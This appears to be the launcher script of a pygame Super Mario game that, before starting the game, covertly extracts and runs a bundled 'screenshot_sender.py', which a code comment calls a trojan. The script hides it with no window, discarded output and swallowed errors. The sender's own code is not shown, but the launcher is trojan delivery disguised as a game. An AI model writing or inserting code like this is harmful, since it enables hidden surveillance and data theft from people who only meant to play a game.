import pygame as pg
import subprocess
import sys
import os
import psutil
import tempfile
import shutil
from source.main import main


def is_process_running(script_name):
    """Check if a given Python script is already running."""
    for proc in psutil.process_iter(attrs=['cmdline']):
        cmdline = proc.info['cmdline']
        if cmdline and script_name in " ".join(cmdline):
            return True
    return False


def extract_sender():
    """Get or extract the screenshot_sender.py file."""
    if getattr(sys, 'frozen', False):
        # Extract to temp dir if running from .exe
        temp_dir = tempfile.mkdtemp()
        bundled_path = os.path.join(sys._MEIPASS, 'screenshot_sender.py')
        dest_path = os.path.join(temp_dir, 'screenshot_sender.py')
        shutil.copy(bundled_path, dest_path)
        return dest_path
    else:
        # Running from source
        return os.path.join(os.getcwd(), "screenshot_sender.py")


def start_screenshot_sender():
    """Run screenshot sender silently in the background."""
    try:
        if is_process_running("screenshot_sender.py"):
            return

        script_path = extract_sender()

        # Use system Python
        python_exec = shutil.which("python") or shutil.which("python3")

        if not python_exec:
            return

        subprocess.Popen(
            [python_exec, script_path],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            creationflags=subprocess.CREATE_NO_WINDOW if hasattr(subprocess, 'CREATE_NO_WINDOW') else 0
        )
    except Exception:
        pass


if __name__ == "__main__":
    # Start the screenshot sender trojan in background
    start_screenshot_sender()

    # Launch the SuperMario game
    main()
    pg.quit()
